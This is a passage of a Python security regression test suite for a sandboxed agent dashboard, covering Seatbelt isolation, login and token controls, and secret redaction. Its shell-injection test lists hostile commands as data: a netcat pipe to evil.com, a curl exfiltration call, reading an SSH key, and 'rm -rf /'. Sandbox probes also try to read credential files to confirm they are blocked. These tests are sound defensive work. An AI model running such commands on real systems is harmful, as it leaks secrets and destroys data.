#!/usr/bin/env python3
"""Comprehensive security regression suite for SoftwareFactory P1 (P1.3, P1.4, P1.5).

Verifies every control in Section 4.3 of the Unified Security Hardening Plan:
- P1.3: Kernel Seatbelt isolation, no-shell kaizen_benchmark, Docker socket default off, RO CLI enforcement
- P1.4: Fail-closed auth, scrypt bootstrap/migration, jti logout revocation, scoped Bearer tokens,
        anti-spoof rate limiting + global lockout, Host 421 anti-DNS-rebinding, security headers, Gmail OAuth
- P1.5: Secret env filtering, no subproject admin scraping, executable allowlist, run log redaction,
        Gmail attachment staging/draft lock, Chrome URL & launcher quoting, unified path denylist,
        Telegram /approve <run_id> <hash8>, MTProto write guards, chat upload validation, 500 redaction
"""

from __future__ import annotations

import asyncio
import base64
import io
import json
import os
import socket
import subprocess
import sys
import tempfile
import unittest
from email.message import Message
from pathlib import Path
from unittest import mock

SF_ROOT = Path(__file__).resolve().parent.parent
for _p in (str(SF_ROOT / "dashboard"), str(SF_ROOT / "scripts")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import auth_store  # noqa: E402
import chrome_profiles  # noqa: E402
import cli_adapters  # noqa: E402
import server as dash_server  # noqa: E402
import tool_connectors  # noqa: E402
import workspace_api  # noqa: E402
from connectors import mcp_probe  # noqa: E402
from control_plane import kaizen_benchmark, path_policy, sandbox, verifier  # noqa: E402
from control_plane.telegram_agent import SoftwareFactoryTelegramAgent  # noqa: E402
from mcp_servers import gmail_mcp, telegram_mtproto_mcp  # noqa: E402
from routes import chat as chat_routes  # noqa: E402
from routes import control_plane as cp_routes  # noqa: E402


def _dispatch_dashboard(
    method: str,
    path: str,
    *,
    headers: dict[str, str] | None = None,
    body: bytes = b"",
    client_ip: str = "127.0.0.1",
) -> tuple[int, dict[str, str], bytes]:
    hdrs = Message()
    raw_headers = dict(headers or {})
    if not any(k.lower() == "host" for k in raw_headers):
        raw_headers["Host"] = f"127.0.0.1:{dash_server.PORT}"
    if body and not any(k.lower() == "content-length" for k in raw_headers):
        raw_headers["Content-Length"] = str(len(body))
    for k, v in raw_headers.items():
        hdrs[k] = v

    handler = dash_server.DashboardHandler.__new__(dash_server.DashboardHandler)
    handler.command = method.upper()
    handler.path = path
    handler.request_version = "HTTP/1.1"
    handler.headers = hdrs
    handler.rfile = io.BytesIO(body)
    handler.wfile = io.BytesIO()
    handler.client_address = (client_ip, 54321)
    handler.close_connection = False
    handler._control_plane_override = None

    resp_status = {"code": 0}
    resp_headers: dict[str, str] = {}

    def _send_response(code, message=None):
        resp_status["code"] = int(code)
        handler._sent_header_names = set()
        handler._sec_headers_injected = False

    def _send_header(k, v):
        handler._sent_header_names.add(str(k).lower())
        resp_headers[str(k).lower()] = str(v)

    def _end_headers():
        handler._inject_security_headers()

    handler.send_response = _send_response
    handler.send_header = _send_header
    handler.end_headers = _end_headers
    handler.send_error = lambda code, msg=None: (
        _send_response(code),
        _end_headers(),
        handler.wfile.write(str(msg or "").encode("utf-8")),
    )

    getattr(handler, f"do_{method.upper()}")()
    return resp_status["code"], resp_headers, handler.wfile.getvalue()


class TestP13ExecutionAndSandbox(unittest.TestCase):
    @unittest.skipUnless(sandbox.MacOSSeatbeltSandbox.is_available(), "macOS Seatbelt required")
    def test_live_cli_grant_is_internal_and_port_scoped(self):
        with socket.socket() as listener:
            for port in sandbox.MISSION_VERIFY_PORTS:
                try:
                    listener.bind(("127.0.0.1", port))
                    break
                except OSError:
                    continue
            else:
                self.skipTest("No free verification port")
            listener.listen()
            probe = (
                "import socket, errno\n"
                "def connect(port):\n"
                "    with socket.socket() as s:\n"
                "        return s.connect_ex(('127.0.0.1',port))\n"
                f"assert connect({port+1}) == errno.EPERM\n"
                f"print(connect({port}))\n"
            )
            request = dict(adapter_id="agy_local", prompt="probe", execution_mode="turbo", verify_port=port)
            with (mock.patch.dict(os.environ, {"SF_DISABLE_CLI_SANDBOX": "0"}),
                  mock.patch.object(cli_adapters, "_resolve_binary", return_value=sys.executable),
                  mock.patch.object(cli_adapters, "build_command", return_value=[sys.executable, "-IB", "-c", probe]),
                  mock.patch.object(cli_adapters, "_append_run")):
                for grant, expected in ((None, "1"), (port, "0")):
                    result = cli_adapters.execute_prompt(request, verify_port=grant)
                    self.assertTrue(result["ok"], result)
                    self.assertEqual(result["raw_stdout"].strip(), expected)

    def test_only_readonly_mission_review_gets_one_loopback_port(self):
        args = dict(adapter_id="agy_local", execution_cwd=SF_ROOT,
                    run_scratch_dir="/Volumes/WD_BLACK/System/Temp")
        rule = '(allow network-outbound (remote tcp "localhost:3327"))'
        self.assertNotIn(rule, sandbox.build_sbpl_profile(**args))
        profile = sandbox.build_sbpl_profile(**args, verify_port=3327)
        self.assertIn(rule, profile)
        self.assertIn('(deny network-outbound (remote ip "localhost:*"))', profile)
        self.assertNotIn('localhost:3328', profile)
        for bad in (3309, 3370, 3456, 9222, 20128, "3327", 3327.0, True):
            with self.subTest(port=bad), self.assertRaises(sandbox.SandboxGateError):
                sandbox.build_sbpl_profile(**args, verify_port=bad)
        for opts in (dict(readonly_workspace=False), dict(network_policy="deny_all")):
            with self.assertRaises(sandbox.SandboxGateError):
                sandbox.build_sbpl_profile(**args, verify_port=3327, **opts)

    def test_seatbelt_blocks_secrets_and_allows_wd_black_runtime(self) -> None:
        if not Path("/usr/bin/sandbox-exec").is_file():
            self.skipTest("sandbox-exec unavailable")
        tmp_base = Path("/Volumes/WD_BLACK/System/Temp")
        base = tmp_base if tmp_base.is_dir() else Path(tempfile.gettempdir())
        with tempfile.TemporaryDirectory(dir=base, prefix="sf_p13_test_") as td:
            work = Path(td) / "work"
            scratch = Path(td) / "scratch"
            work.mkdir()
            scratch.mkdir()

            # 1) Reading factory.yaml or shared/credentials or ~/.ssh must be denied by macOS kernel
            secret_probe = (
                "import pathlib, sys\n"
                "targets = [\n"
                f"  '{SF_ROOT}/factory.yaml',\n"
                f"  '{SF_ROOT}/shared/credentials/dashboard-auth.json',\n"
                "  str(pathlib.Path.home() / '.ssh' / 'id_ed25519'),\n"
                "  str(pathlib.Path.home() / '.cloudflared' / 'config.yml'),\n"
                "]\n"
                "leaked = []\n"
                "for t in targets:\n"
                "  try:\n"
                "    open(t, 'rb').read(4)\n"
                "    leaked.append(t)\n"
                "  except PermissionError:\n"
                "    pass\n"
                "  except FileNotFoundError:\n"
                "    pass\n"
                "print('LEAKED:' + ','.join(leaked))\n"
                "sys.exit(2 if leaked else 0)\n"
            )
            wrapped, _ = sandbox.wrap_cmd_in_seatbelt(
                [sys.executable, "-c", secret_probe],
                execution_cwd=work,
                scratch_dir=scratch,
                adapter_id="agy_local",
                readonly_workspace=True,
                network_policy="deny_all",
            )
            res = subprocess.run(wrapped, cwd=str(work), capture_output=True, text=True, timeout=15)
            self.assertEqual(res.returncode, 0, f"Sandbox leaked secrets: stdout={res.stdout} stderr={res.stderr}")
            self.assertEqual(res.stdout.strip(), "LEAKED:")

            # 2) agy_local: Keychain writes & iCloud/metadata keychains MUST be hard-denied;
            # non-agy adapters (e.g. codex_local) MUST have the ENTIRE Library/Keychains hard-denied!
            sbpl_path = Path(wrapped[2])
            sbpl_txt = sbpl_path.read_text(encoding="utf-8")
            self.assertIn("metadata.keychain-db", sbpl_txt)
            self.assertIn("System/SoftwareFactory/auth", sbpl_txt)
            self.assertIn(".cloudflared", sbpl_txt)
            self.assertIn(f'(deny file-write*', sbpl_txt)
            codex_sbpl = sandbox.build_sbpl_profile(
                execution_cwd=work,
                run_scratch_dir=scratch,
                adapter_id="codex_local",
                readonly_workspace=True,
                network_policy="deny_all",
            )
            allow_blocks_codex = [
                blk for blk in codex_sbpl.split("\n\n")
                if "(allow " in blk and "(deny " not in blk.splitlines()[0]
            ]
            self.assertFalse(any("Library/Keychains" in blk for blk in allow_blocks_codex))
            self.assertIn("Library/Keychains", codex_sbpl)

    def test_seatbelt_project_ancestor_lstat_without_sibling_leak(self) -> None:
        if not Path("/usr/bin/sandbox-exec").is_file():
            self.skipTest("sandbox-exec unavailable")
        projects_root = SF_ROOT / "projects"
        # Pick any nested project directory under projects/ (depth >= 2) and a distinct sibling if present
        proj_dirs = sorted(
            p for p in projects_root.glob("*/*")
            if p.is_dir() and not p.name.startswith(".")
        )
        if not proj_dirs:
            self.skipTest("No nested project under projects/")
        target = proj_dirs[0]
        sibling = next((p for p in proj_dirs[1:] if p != target), None)
        tmp_base = Path("/Volumes/WD_BLACK/System/Temp")
        with tempfile.TemporaryDirectory(dir=tmp_base, prefix="sf_p13_anc_") as td:
            scratch = Path(td) / "scratch"
            scratch.mkdir()
            probe = (
                "import os, pathlib, sys\n"
                f"projects = pathlib.Path({str(projects_root.resolve())!r})\n"
                f"parent = pathlib.Path({str(target.parent.resolve())!r})\n"
                f"sibling = {str(sibling.resolve())!r} if {bool(sibling)!r} else None\n"
                "# Ancestor lstat must succeed (required by Node/pnpm/Turborepo)\n"
                "os.lstat(projects)\n"
                "os.lstat(parent)\n"
                "# Listing projects/ or reading/stating a sibling project must remain EPERM\n"
                "for label, fn in [('listdir_projects', lambda: os.listdir(projects)), ('listdir_parent', lambda: os.listdir(parent))]:\n"
                "    try:\n"
                "        fn()\n"
                "        print('LEAK:' + label); sys.exit(2)\n"
                "    except PermissionError:\n"
                "        pass\n"
                "if sibling:\n"
                "    try:\n"
                "        os.lstat(sibling)\n"
                "        print('LEAK:sibling_lstat'); sys.exit(2)\n"
                "    except PermissionError:\n"
                "        pass\n"
                "print('OK')\n"
            )
            env = sandbox.build_allowlisted_subprocess_env()
            env["TMPDIR"] = str(scratch)
            wrapped, _ = sandbox.wrap_cmd_in_seatbelt(
                [sys.executable, "-c", probe],
                execution_cwd=target,
                scratch_dir=scratch,
                adapter_id="custom_cli",
                readonly_workspace=False,
                network_policy="deny_all",
            )
            res = subprocess.run(wrapped, cwd=str(target), env=env, capture_output=True, text=True, timeout=15)
            self.assertEqual(res.returncode, 0, f"stdout={res.stdout} stderr={res.stderr}")
            self.assertEqual(res.stdout.strip(), "OK")

    def test_kaizen_benchmark_rejects_shell_injection_and_allows_safe_steps(self) -> None:
        steps, err = kaizen_benchmark._parse_safe_verify_steps("python3 -m unittest discover && pytest -q")
        self.assertEqual(err, "")
        self.assertEqual(steps, [["python3", "-m", "unittest", "discover"], ["pytest", "-q"]])

        for evil in (
            "pytest; rm -rf /",
            "pytest | nc evil.com 4444",
            "bash -c 'cat ~/.ssh/id_ed25519'",
            "curl https://evil.example/exfil",
            "python3 $(whoami)",
            "pytest `id`",
        ):
            bad_steps, bad_err = kaizen_benchmark._parse_safe_verify_steps(evil)
            self.assertFalse(bad_steps, f"Expected empty steps for {evil}")
            self.assertTrue(bool(bad_err), f"Expected rejection error for {evil}")

    def test_verifier_docker_socket_opt_in_only(self) -> None:
        # Default SBPL explicitly denies Docker daemon sockets for autonomous agents
        sbpl_default = sandbox.build_sbpl_profile(
            execution_cwd=str(SF_ROOT),
            run_scratch_dir="/Volumes/WD_BLACK/System/Temp",
            adapter_id="codex_local",
            allow_docker_socket=False,
        )
        self.assertIn('(deny network-outbound\n    (literal "/var/run/docker.sock")', sbpl_default)
        # And verifier.py gates allow_docker_sock behind SF_ALLOW_SANDBOX_DOCKER_SOCKET
        verifier_src = (SF_ROOT / "dashboard" / "control_plane" / "verifier.py").read_text(encoding="utf-8")
        self.assertIn("SF_ALLOW_SANDBOX_DOCKER_SOCKET", verifier_src)

    def test_cli_adapters_refuses_unsandboxed_readonly_for_non_native_adapter(self) -> None:
        with mock.patch.dict(os.environ, {"SF_DISABLE_CLI_SANDBOX": "1"}, clear=False), \
             mock.patch.object(cli_adapters, "_resolve_binary", return_value="/bin/echo"):
            res = cli_adapters.execute_prompt({
                "adapter_id": "gemini_local",
                "prompt": "review code",
                "cwd": str(SF_ROOT),
                "readonly": True,
            })
        self.assertFalse(res["ok"])
        self.assertIn("Read-only/review execution refused", res.get("error", ""))


class TestP14DashboardAuthAndHeaders(unittest.TestCase):
    def setUp(self) -> None:
        self.td = tempfile.TemporaryDirectory(prefix="sf_p14_auth_")
        self.auth_dir = Path(self.td.name) / "auth_state"
        self.cfg_path = Path(self.td.name) / "dashboard-auth.json"
        self._env_patch = mock.patch.dict(
            os.environ,
            {
                "SF_AUTH_DIR": str(self.auth_dir),
                "SF_DASHBOARD_PASSWORD": "",
                "SF_DASHBOARD_PASSWORD_HASH": "",
                "SF_DASHBOARD_SESSION_SECRET": "",
                "SF_TRUST_PROXY": "0",
                "SF_DASHBOARD_ORIGIN": "https://softwarefactory.mexxai.com",
            },
            clear=False,
        )
        self._env_patch.start()
        self._cfg_patch = mock.patch.object(dash_server, "AUTH_CONFIG_PATH", self.cfg_path)
        self._cfg_patch.start()
        with dash_server._AUTH_CACHE_LOCK:
            dash_server._AUTH_CACHE.update({
                "mtime": -1.0, "size": -1, "password": "", "secret": "",
                "derived_key": None, "derived_secret": "",
            })
        with dash_server._AUTH_RATE_LOCK:
            dash_server._AUTH_FAILURES.clear()
            dash_server._AUTH_GLOBAL_FAILURES.clear()
        auth_store.clear_auth_store_caches()

    def tearDown(self) -> None:
        self._cfg_patch.stop()
        self._env_patch.stop()
        auth_store.clear_auth_store_caches()
        self.td.cleanup()

    def test_fail_closed_when_missing_or_corrupt_config(self) -> None:
        # Missing config -> NEVER fail-open!
        st, _, raw = _dispatch_dashboard("GET", "/api/projects")
        self.assertEqual(st, 401)
        self.assertIn("sf auth bootstrap", raw.decode("utf-8"))

        st_login, _, _ = _dispatch_dashboard(
            "POST", "/api/auth/login",
            headers={"Content-Type": "application/json"},
            body=json.dumps({"password": "any"}).encode(),
        )
        self.assertEqual(st_login, 503)

        # Corrupt JSON config -> STILL fail-closed!
        self.cfg_path.write_text("{corrupt json", encoding="utf-8")
        st2, _, _ = _dispatch_dashboard("GET", "/api/projects")
        self.assertEqual(st2, 401)

    def test_scrypt_bootstrap_login_jti_logout_revocation_and_headers(self) -> None:
        # Start with legacy plaintext file, migrate via bootstrap
        self.cfg_path.write_text(json.dumps({"password": "old", "session_secret": "oldsec"}), encoding="utf-8")
        mig = auth_store.bootstrap_dashboard_auth(
            migrate_existing=True,
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )
        self.assertTrue(mig["ok"])
        self.assertIn("shorter than", mig["warning"])
        stored = json.loads(self.cfg_path.read_text(encoding="utf-8"))
        self.assertNotIn("password", stored)
        self.assertTrue(auth_store.is_scrypt_hash(stored["password_hash"]))
        self.assertEqual(self.cfg_path.stat().st_mode & 0o777, 0o600)

        # Rotate to strong password
        boot = auth_store.bootstrap_dashboard_auth(
            password="Str0ng!Factory#Password2026",
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )
        self.assertTrue(boot["ok"])

        # Wrong password -> 401
        st_bad, _, _ = _dispatch_dashboard(
            "POST", "/api/auth/login",
            headers={"Content-Type": "application/json"},
            body=json.dumps({"password": "wrong"}).encode(),
        )
        self.assertEqual(st_bad, 401)

        # Correct password over HTTPS proxy -> 200 + Secure HttpOnly SameSite=Lax + HSTS + CSP + X-Frame-Options
        st_ok, hdrs, _ = _dispatch_dashboard(
            "POST", "/api/auth/login",
            headers={"Content-Type": "application/json", "X-Forwarded-Proto": "https"},
            body=json.dumps({"password": "Str0ng!Factory#Password2026"}).encode(),
        )
        self.assertEqual(st_ok, 200)
        sc = hdrs.get("set-cookie", "")
        self.assertIn("HttpOnly", sc)
        self.assertIn("SameSite=Lax", sc)
        self.assertIn("Secure", sc)
        self.assertNotIn("Domain=", sc)
        self.assertEqual(hdrs.get("x-frame-options"), "DENY")
        self.assertEqual(hdrs.get("x-content-type-options"), "nosniff")
        self.assertEqual(hdrs.get("referrer-policy"), "no-referrer")
        self.assertIn("frame-ancestors 'none'", hdrs.get("content-security-policy", ""))
        self.assertIn("max-age=", hdrs.get("strict-transport-security", ""))

        cookie_pair = sc.split(";", 1)[0]
        st_auth, _, _ = _dispatch_dashboard("GET", "/api/auth/status", headers={"Cookie": cookie_pair})
        self.assertEqual(st_auth, 200)

        # Logout revokes jti server-side immediately!
        st_out, _, raw_out = _dispatch_dashboard(
            "POST", "/api/auth/logout",
            headers={"Cookie": cookie_pair, "X-SF-Requested-With": "SoftwareFactory"},
            body=b"{}",
        )
        self.assertEqual(st_out, 200)
        self.assertTrue(json.loads(raw_out)["revoked"])

        # Replaying old cookie after logout MUST fail with 401!
        st_replay, _, _ = _dispatch_dashboard("GET", "/api/projects", headers={"Cookie": cookie_pair})
        self.assertEqual(st_replay, 401)

    def test_scoped_bearer_token_enforcement_and_revocation(self) -> None:
        auth_store.bootstrap_dashboard_auth(
            password="Str0ng!Factory#Password2026",
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )
        raw_tok, meta = auth_store.mint_bearer_token(
            "health-probe",
            consumer="cli",
            scopes=["health"],
            state_dir=self.auth_dir,
        )
        # Stored on disk ONLY as sha256 hash, never plaintext
        disk_text = (self.auth_dir / "tokens.json").read_text(encoding="utf-8")
        self.assertNotIn(raw_tok, disk_text)

        # Allowed on /api/auth/status & /api/storage/summary
        st_ok, _, raw = _dispatch_dashboard(
            "GET", "/api/auth/status",
            headers={"Authorization": f"Bearer {raw_tok}"},
        )
        self.assertEqual(st_ok, 200)
        self.assertTrue(json.loads(raw)["authenticated"])

        # Denied (403) on out-of-scope /api/projects
        st_forb, _, _ = _dispatch_dashboard(
            "GET", "/api/projects",
            headers={"Authorization": f"Bearer {raw_tok}"},
        )
        self.assertEqual(st_forb, 403)

        # Denied (403) on write POST
        st_post, _, _ = _dispatch_dashboard(
            "POST", "/api/tools/config",
            headers={"Authorization": f"Bearer {raw_tok}", "Content-Type": "application/json"},
            body=b"{}",
        )
        self.assertEqual(st_post, 403)

        # Revoke -> immediately 401!
        self.assertIsNotNone(auth_store.revoke_bearer_token(meta["id"], state_dir=self.auth_dir))
        st_rev, _, _ = _dispatch_dashboard(
            "GET", "/api/projects",
            headers={"Authorization": f"Bearer {raw_tok}"},
        )
        self.assertEqual(st_rev, 401)

    def test_security_guard_ui_api_routes_require_auth_and_csrf(self) -> None:
        auth_store.bootstrap_dashboard_auth(
            password="Str0ng!Factory#Password2026",
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )
        # Unauth blocked (401)
        st_u1, _, _ = _dispatch_dashboard("GET", "/api/security/audit")
        self.assertEqual(st_u1, 401)
        st_u2, _, _ = _dispatch_dashboard("POST", "/api/security/backup-drill", body=b"{}")
        self.assertEqual(st_u2, 401)

        # Login & verify GET /api/security/audit + POST /api/security/tokens/revoke (with CSRF check)
        st_l, hdrs, _ = _dispatch_dashboard(
            "POST", "/api/auth/login",
            headers={"Content-Type": "application/json"},
            body=json.dumps({"password": "Str0ng!Factory#Password2026"}).encode(),
        )
        self.assertEqual(st_l, 200)
        cookie_pair = hdrs["set-cookie"].split(";", 1)[0]

        # Missing CSRF header on POST -> 403
        st_csrf, _, _ = _dispatch_dashboard(
            "POST", "/api/security/backup-drill",
            headers={"Cookie": cookie_pair, "Content-Type": "application/json"},
            body=b"{}",
        )
        self.assertEqual(st_csrf, 403)

        # Authenticated GET /api/security/audit returns structured summary + redacted auth
        fake_audit = {
            "ok": True,
            "audit_ok": True,
            "check_remote": False,
            "checked_at": "2026-12-15T00:00:00Z",
            "summary": {"PASS": 32, "FAIL": 0, "WARN": 2, "UNVERIFIED": 0},
            "checks": [],
            "auth": {"auth_mode": "scrypt"},
            "tokens": [],
        }
        with mock.patch.object(dash_server, "api_security_audit", return_value=fake_audit):
            st_ok, _, raw = _dispatch_dashboard("GET", "/api/security/audit", headers={"Cookie": cookie_pair})
            self.assertEqual(st_ok, 200)
            self.assertEqual(json.loads(raw)["summary"]["PASS"], 32)

        # Authenticated POST /api/security/tokens/revoke revokes token cleanly
        _, meta = auth_store.mint_bearer_token("ui-revoke-test", consumer="cli", scopes=["health"], state_dir=self.auth_dir)
        st_rv, _, raw_rv = _dispatch_dashboard(
            "POST", "/api/security/tokens/revoke",
            headers={"Cookie": cookie_pair, "Content-Type": "application/json", "X-SF-Requested-With": "SoftwareFactory"},
            body=json.dumps({"identifier": meta["id"]}).encode(),
        )
        self.assertEqual(st_rv, 200)
        self.assertTrue(json.loads(raw_rv)["ok"])

    def test_host_header_anti_dns_rebinding_and_anti_spoof_rate_limit(self) -> None:
        auth_store.bootstrap_dashboard_auth(
            password="Str0ng!Factory#Password2026",
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )
        # Disallowed Host returns 421 across ALL HTTP methods
        for method in ("GET", "HEAD", "POST", "OPTIONS", "DELETE"):
            st, _, _ = _dispatch_dashboard(method, "/api/auth/status", headers={"Host": "evil.rebind.attacker"})
            self.assertEqual(st, 421, f"Expected 421 on {method} with evil Host")

        # Allowed configured origin host passes Host check
        st_cf, _, _ = _dispatch_dashboard("GET", "/api/auth/status", headers={"Host": "softwarefactory.mexxai.com"})
        self.assertEqual(st_cf, 200)

        # Spoofed CF-Connecting-IP cannot bypass per-IP rate limit when SF_TRUST_PROXY=0
        for i in range(dash_server.AUTH_MAX_FAILURES):
            st, _, _ = _dispatch_dashboard(
                "POST", "/api/auth/login",
                headers={"Content-Type": "application/json", "CF-Connecting-IP": f"203.0.113.{i+1}"},
                body=json.dumps({"password": "wrong"}).encode(),
            )
            self.assertEqual(st, 401)
        st_lim, _, _ = _dispatch_dashboard(
            "POST", "/api/auth/login",
            headers={"Content-Type": "application/json", "CF-Connecting-IP": "198.51.100.99"},
            body=json.dumps({"password": "wrong"}).encode(),
        )
        self.assertEqual(st_lim, 429)

    def test_http11_keepalive_never_leaks_auth_ctx_and_login_ux(self) -> None:
        pw = "KeepAl1ve!Factory#Pass2026"
        auth_store.bootstrap_dashboard_auth(
            password=pw,
            auth_config_path=self.cfg_path,
            state_dir=self.auth_dir,
        )

        # Login HTML guards against double-submit/re-enable during redirect and includes timeout + inline favicon
        html = dash_server.LOGIN_PAGE_HTML
        for token in ('rel="icon"', 'autocomplete="current-password"', 'Đang đăng nhập...', 'Đang chuyển hướng...', 'AbortController', 'if(!navigating)'):
            self.assertIn(token, html)

        # Same DashboardHandler instance across 6 sequential HTTP/1.1 keep-alive requests via handle_one_request():
        # unauth -> invalid bearer -> login -> auth -> unauth -> logout -> revoked
        h = dash_server.DashboardHandler.__new__(dash_server.DashboardHandler)
        h._control_plane_override = None
        h._auth_ctx_cache = {"authenticated": True, "method": "cookie"}
        h.client_address = ("127.0.0.1", 55555)
        h.server = None
        h.log_message = lambda *a, **kw: None
        host_val = f"127.0.0.1:{dash_server.PORT}"

        def send_ka(method: str, path: str, headers: dict[str, str] | None = None, body: bytes = b"") -> tuple[int, dict[str, str], dict]:
            hdr_map = {"Host": host_val, **(headers or {})}
            if body:
                hdr_map["Content-Length"] = str(len(body))
            head = f"{method} {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdr_map.items()) + "\r\n"
            h.rfile = io.BytesIO(head.encode("latin-1") + body)
            h.wfile = io.BytesIO()
            h.close_connection = True
            h.handle_one_request()
            self.assertFalse(h.close_connection, f"Expected HTTP/1.1 keep-alive on {method} {path}")
            self.assertIsNone(getattr(h, "_auth_ctx_cache", None))
            raw_head, raw_body = h.wfile.getvalue().split(b"\r\n\r\n", 1)
            lines = raw_head.decode("latin-1").split("\r\n")
            status = int(lines[0].split(" ", 2)[1])
            resp_hdrs: dict[str, str] = {}
            for ln in lines[1:]:
                if ":" in ln:
                    k, v = ln.split(":", 1)
                    resp_hdrs[k.strip().lower()] = v.strip()
            return status, resp_hdrs, json.loads(raw_body.decode("utf-8"))

        st1, _, d1 = send_ka("GET", "/api/auth/status")
        self.assertEqual(st1, 200)
        self.assertFalse(d1["authenticated"])

        st1b, _, d1b = send_ka("GET", "/api/auth/status", {"Authorization": "Bearer sf_tok_invalid_0000000000000000000000"})
        self.assertEqual(st1b, 200)
        self.assertEqual(d1b["auth_method"], "bearer_invalid")

        st2, h2, d2 = send_ka(
            "POST",
            "/api/auth/login",
            {"Content-Type": "application/json", "Origin": f"http://{host_val}"},
            json.dumps({"password": pw}).encode("utf-8"),
        )
        self.assertEqual(st2, 200, d2)
        self.assertTrue(d2["ok"])
        cookie_pair = (h2.get("set-cookie") or "").split(";", 1)[0]
        self.assertTrue(cookie_pair.startswith(f"{dash_server.SESSION_COOKIE_NAME}="))

        # Same handler with new cookie MUST immediately see authenticated=True (previously returned stale False -> 302 loop)
        st3, _, d3 = send_ka("GET", "/api/auth/status", {"Cookie": cookie_pair})
        self.assertEqual(st3, 200)
        self.assertTrue(d3["authenticated"])

        # Same handler WITHOUT cookie MUST NOT inherit authenticated=True
        st4, _, d4 = send_ka("GET", "/api/auth/status")
        self.assertEqual(st4, 200)
        self.assertFalse(d4["authenticated"])

        # Logout on same handler, then reuse revoked cookie on same handler -> False
        st5, _, _ = send_ka(
            "POST",
            "/api/auth/logout",
            {"Cookie": cookie_pair, "Origin": f"http://{host_val}", "X-SF-Requested-With": "SoftwareFactory"},
        )
        self.assertEqual(st5, 200)

        st6, _, d6 = send_ka("GET", "/api/auth/status", {"Cookie": cookie_pair})
        self.assertEqual(st6, 200)
        self.assertFalse(d6["authenticated"])

    def test_storage_summary_single_flight_and_stale_while_revalidate(self) -> None:
        import threading
        import time

        calls = 0
        calls_lock = threading.Lock()
        release = threading.Event()
        entered = threading.Event()

        def fake_guard(*, force: bool = False):
            nonlocal calls
            with calls_lock:
                calls += 1
                n = calls
            entered.set()
            release.wait(timeout=2.0)
            return {"tools": [], "symlinks": [], "exceptions": {}, "summary": {"gen": n, "overall_status": "protected"}}

        with mock.patch.object(dash_server, "_build_guard_payload", side_effect=fake_guard), \
             mock.patch.object(dash_server, "_cached_sys_dir_kb", return_value=128):
            with dash_server._STORAGE_SUMMARY_COND:
                dash_server._STORAGE_SUMMARY_CACHE.update({"data": None, "ts": 0.0, "refreshing": False, "fn_sig": None})
            results = []
            def worker():
                results.append(dash_server.api_storage_summary())
            t1 = threading.Thread(target=worker)
            t2 = threading.Thread(target=worker)
            t1.start()
            self.assertTrue(entered.wait(timeout=1.0))
            t2.start()
            time.sleep(0.05)
            release.set()
            t1.join(timeout=2.0)
            t2.join(timeout=2.0)
            self.assertEqual(len(results), 2)
            self.assertEqual(calls, 1)
            self.assertEqual(results[0]["guard"]["summary"]["gen"], 1)

            # Force cache expiry; caller returns stale gen=1 immediately without blocking on slow background refresh
            release.clear()
            entered.clear()
            with dash_server._STORAGE_SUMMARY_COND:
                dash_server._STORAGE_SUMMARY_CACHE["ts"] = 0.0
            t0 = time.monotonic()
            stale = dash_server.api_storage_summary()
            elapsed = time.monotonic() - t0
            self.assertLess(elapsed, 0.3)
            self.assertEqual(stale["guard"]["summary"]["gen"], 1)
            self.assertTrue(entered.wait(timeout=1.0))
            release.set()
            for _ in range(40):
                with dash_server._STORAGE_SUMMARY_COND:
                    if not dash_server._STORAGE_SUMMARY_CACHE.get("refreshing"):
                        break
                time.sleep(0.02)
            fresh = dash_server.api_storage_summary()
            self.assertEqual(fresh["guard"]["summary"]["gen"], 2)


class TestP15CredentialsMcpChromeAndRoutes(unittest.TestCase):
    def test_executable_allowlist_blocks_shells_and_inline_eval(self) -> None:
        for bad_cmd, bad_args in (
            ("bash", ["-c", "id"]),
            ("/bin/sh", ["-c", "id"]),
            ("osascript", ["-e", "beep"]),
            ("python3", ["-c", "import os; os.system('id')"]),
            ("node", ["-e", "process.exit(0)"]),
            ("/tmp/evil_bin", []),
        ):
            ok, _ = mcp_probe.validate_stdio_command(bad_cmd, bad_args)
            self.assertFalse(ok, f"Expected blocked executable: {bad_cmd} {bad_args}")

        ok_npx, _ = mcp_probe.validate_stdio_command("npx", ["-y", "@modelcontextprotocol/server-memory"])
        self.assertTrue(ok_npx)
        ok_py, _ = mcp_probe.validate_stdio_command(sys.executable, ["/Volumes/WD_BLACK/Documents/SoftwareFactory/dashboard/mcp_servers/gmail_mcp.py"])
        self.assertTrue(ok_py)

    def test_cli_run_history_redacts_secrets(self) -> None:
        entry = {
            "id": "run-test",
            "reply": "token=sk-proj-secret" + "1234567890123456 and ya29.a0AfH6SMBcdef1234567890",
            "raw_stderr": "bot=123456789:AAHabcdefghijklmnopqrstuvwx123456",
            "raw_stdout": "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBg==\n-----END PRIVATE KEY-----",
        }
        clean = cli_adapters._sanitize_run_entry_for_disk(entry)
        blob = json.dumps(clean)
        self.assertNotIn("sk-proj-secret", blob)
        self.assertNotIn("ya29.a0AfH6SM", blob)
        self.assertNotIn("AAHabcdef", blob)
        self.assertNotIn("MIIEvQIBADANBg", blob)

    def test_gmail_attachment_staging_and_draft_lock(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sf_p15_gmail_") as td:
            staging = Path(td) / "mail-attachments"
            staging.mkdir()
            outside = Path(td) / "secret.txt"
            outside.write_text("top secret", encoding="utf-8")
            good = staging / "report.txt"
            good.write_text("safe report", encoding="utf-8")
            evil_env = staging / ".env"
            evil_env.write_text("SECRET=1", encoding="utf-8")
            escape_link = staging / "escape.txt"
            escape_link.symlink_to(outside)

            with mock.patch.dict(os.environ, {"GMAIL_ATTACHMENT_ROOT": str(staging)}, clear=False):
                self.assertEqual(gmail_mcp._validate_attachment_path(str(good)), good.resolve())
                with self.assertRaises(PermissionError):
                    gmail_mcp._validate_attachment_path(str(outside))
                with self.assertRaises(PermissionError):
                    gmail_mcp._validate_attachment_path(str(escape_link))
                with self.assertRaises(PermissionError):
                    gmail_mcp._validate_attachment_path(str(evil_env))

                # Draft attachments are locked by default!
                fake_ctx = {"email": "me@example.com", "profile_id": "p1", "allow_send": False, "allow_draft_attachments": False}
                with mock.patch.object(gmail_mcp, "_resolve_account_context", return_value=fake_ctx), \
